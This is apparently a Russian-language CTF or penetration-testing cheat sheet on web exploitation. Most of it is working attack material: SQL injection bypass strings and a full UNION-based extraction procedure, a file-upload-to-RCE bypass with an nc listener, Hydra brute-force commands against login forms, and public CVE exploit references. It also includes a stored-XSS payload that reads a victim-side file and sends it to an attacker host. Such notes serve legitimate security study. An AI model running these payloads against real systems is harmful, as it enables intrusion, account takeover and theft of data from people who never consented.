# 2. Web Exploitation

## SQL Injection

Базовый auth bypass:
```sql
' OR 1=1--
'||1;#
```
Обе формы решают одну задачу — сделать условие `WHERE` всегда истинным и
закомментировать остаток запроса; конкретный синтаксис (`--`, `#`, `/*`)
зависит от СУБД (MySQL принимает `#` и `-- ` с пробелом, MSSQL/Oracle —
только `--`).

UNION-based извлечение схемы/данных (пример из практики, 10 колонок):
```
search=1337'union+select+1,2,3,(select+group_concat(table_name)+from+information_schema.tables+where+table_schema='<db>'),5,6,7,8,9,10--+-
search=1337'union+select+1,2,3,(select+*+from+<table>),5,6,7,8,9,10--+-
```

## Методология UNION-based SQLi (правильный порядок)

Важно идти именно в такой последовательности — каждый шаг даёт данные,
необходимые для следующего:

1. **Подтвердить инъекцию.** Подать `'`, `"`, `')`  и т.п. → смотреть на
   ошибку СУБД или изменение поведения страницы по сравнению с `baseline`
   (например, `1` и `1'` дают разный результат).
   ```
   search=test'
   ```
2. **Определить число колонок в исходном запросе** — ОБЯЗАТЕЛЬНО до
   `UNION SELECT`, иначе он просто не выполнится (ошибка
   "different number of columns").
   ```
   search=test' ORDER BY 1--
   search=test' ORDER BY 2--
   ... (увеличивать, пока не словите ошибку — N-1 и есть число колонок)
   ```
   либо через сам UNION с NULL (NULL проходит под любой тип данных):
   ```
   search=test' UNION SELECT NULL,NULL,NULL--
   ```
3. **Найти, какие колонки отображаются на странице** — подставить в
   каждую позицию уникальную метку и посмотреть, где она появится в
   ответе:
   ```
   search=test' UNION SELECT 1,2,3,4,5,6,7,8,9,10--
   ```
   Отображаемые колонки — единственные, куда имеет смысл подставлять
   дальнейшие подзапросы.
4. **Определить СУБД и её версию** (синтаксис и системные таблицы в
   следующих шагах у всех разные!):
   ```sql
   -- MySQL/MariaDB
   UNION SELECT @@version,2,3,...--
   -- MSSQL
   UNION SELECT @@version,2,3,...--
   -- PostgreSQL
   UNION SELECT version(),2,3,...--
   -- Oracle
   UNION SELECT banner,2,3,... FROM v$version--
   ```
   Заодно полезно сразу вытащить текущую БД/юзера — пригодится на шаге 5:
   ```sql
   UNION SELECT database(),user(),3,...--      -- MySQL
   UNION SELECT current_database(),current_user,3,...--  -- PostgreSQL
   ```
5. **Перечислить таблицы доступной схемы/БД** (на MySQL/MSSQL/PostgreSQL —
   через `information_schema`, в Oracle — через `all_tables`):
   ```sql
   search=1337'union+select+1,2,3,(select+group_concat(table_name)+from+information_schema.tables+where+table_schema='<db>'),5,6,7,8,9,10--+-
   ```
6. **Перечислить колонки нужной таблицы** (`information_schema.columns`,
   фильтр по `table_name`):
   ```sql
   SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='<table>'
   ```
7. **Извлечь данные** из найденной таблицы/колонок (на этом шаге
   большинство реальных заданий и заканчиваются):
   ```sql
   search=1337'union+select+1,2,3,(select+*+from+<table>),5,6,7,8,9,10--+-
   ```
   Если нужных колонок несколько, а отображаемая колонка одна —
   склеивать через `concat(col1,0x3a,col2,...)` (MySQL) или `||` (Oracle/
   PostgreSQL), чтобы вывести несколько значений в одном поле.

Коротко: **подтвердить инъекцию → число колонок → отображаемые колонки →
тип/версия СУБД → имя БД → таблицы → колонки → данные.** Пропуск шага 2
или 4 — самая частая причина, почему "рабочий" пейлоад из интернета не
срабатывает на конкретной цели.

Полный справочник синтаксиса под разные СУБД:
[PortSwigger SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

## File Upload → RCE
Типичный обход фильтра расширений (перехват запроса в Burp и переименование
payload'а):
```
shell.php  →  shell.phar / shell.php.jpg / shell.jpg.phar  (в зависимости от того,
                как сервер определяет тип файла)
```
Воркфлоу: перехватить запрос загрузки в Burp Suite → подменить
имя/контент-тайп → отправить → запустить листенер → обратиться к
загруженному файлу напрямую по URL.
```bash
nc -lnvp 9001
```

## Известные CVE, которые встречались
- **Pluck CMS 4.7.13** — authenticated file upload RCE (CVE-2020-29607).
  PoC: `github.com/estebanzarate/CVE-2020-29607-...` или
  `github.com/Hacker5preme/Exploits/tree/main/CVE-2020-29607-Exploit`
  ```bash
  python3 exploit.py <target> 80 <password> /app/pluck-4.7.13
  ```
- **osCommerce 2.3.4** — публичный RCE-эксплойт (искать по версии на
  exploit-db).
- **Umbraco CMS** — authenticated RCE через backoffice:
  `github.com/noraj/Umbraco-RCE`
- **WordPress** — брут логина (`wpscan`/`hydra`), уязвимая тема/плагин
  (например уязвимый `archive.php` в кастомной теме — читать исходники
  темы на предмет `include`/`eval` по пользовательскому вводу).

## Auth bypass / логика на клиенте
Если при вводе неверных кредов запрос на сервер не уходит — проверка идёт
на клиенте (JS). Смотреть исходный код / DevTools — креды либо захардкожены,
либо сравнение видно в коде.

## Brute force веб-форм (Hydra)
```bash
hydra -L <userlist> -p <single_pass> <target> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PWD^:Invalid username" -t 10

hydra -l <user> -P <wordlist> <target> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PWD^:<failure_string>" -t 30
```
`<failure_string>` — уникальная подстрока, которая встречается в ответе
ТОЛЬКО при неудачном логине (отличать от успешного редиректа).

Пример с другим приложением (SquirrelMail) — показывает, что синтаксис
`http-post-form` одинаков для любой формы логина, меняются только путь,
имена полей и строка неудачи:
```bash
hydra -l <user> -P <wordlist> <target> http-post-form \
  "/squirrelmail/src/login.php:login_username=^USER^&secretkey=^PWD^&js_autodetect_results=1&just_logged_in=1:Unknown user or password incorrect." -F -t 10
```
`-F` — остановить атаку после первого найденного валидного пароля.

## XSS — эксфильтрация данных через fetch
Если найден **stored XSS** (payload сохраняется и выполняется у другого
пользователя/админа при просмотре страницы), классический способ вытащить
данные — заставить браузер жертвы прочитать интересующий файл/эндпоинт и
отправить содержимое на свой сервер:
```html
<script>fetch("http://127.0.0.1/dir/pass.txt").then(r=>r.text()).then(t=>fetch("http://<attacker-ip>:5555?q="+btoa(t),{mode:"no-cors"}))</script>
```
Разбор:
- Первый `fetch` идёт **от имени браузера жертвы** (используются её
  cookies/сессия) к пути, который сам по себе может быть недоступен
  снаружи (`127.0.0.1` — т.е. цель читает файл со своего же сервера).
- `btoa(t)` — base64, чтобы не ломать URL спецсимволами.
- Второй `fetch` на свой listener (`nc -lnvp 5555` или простой HTTP-сервер)
  с `mode: "no-cors"` — чтобы браузер не блокировал кросс-доменный запрос
  (ответ не читается, важна только сама отправка данных через query string).
- Условие эксплуатации: XSS должен быть **stored** (или reflected, доставленный
  жертве, например, через ссылку/CSRF), и сама жертва должна иметь доступ к
  запрашиваемому ресурсу (сессия/IP-based access), которого у атакующего
  напрямую нет.

## JWT / токены
Если приложение использует JWT — проверять `alg: none`, слабый секрет
(brute force через `jwt_tool`/`hashcat -m 16500`), подмену payload'а
(например, роли `admin: false → true`) и пересборку токена вручную.
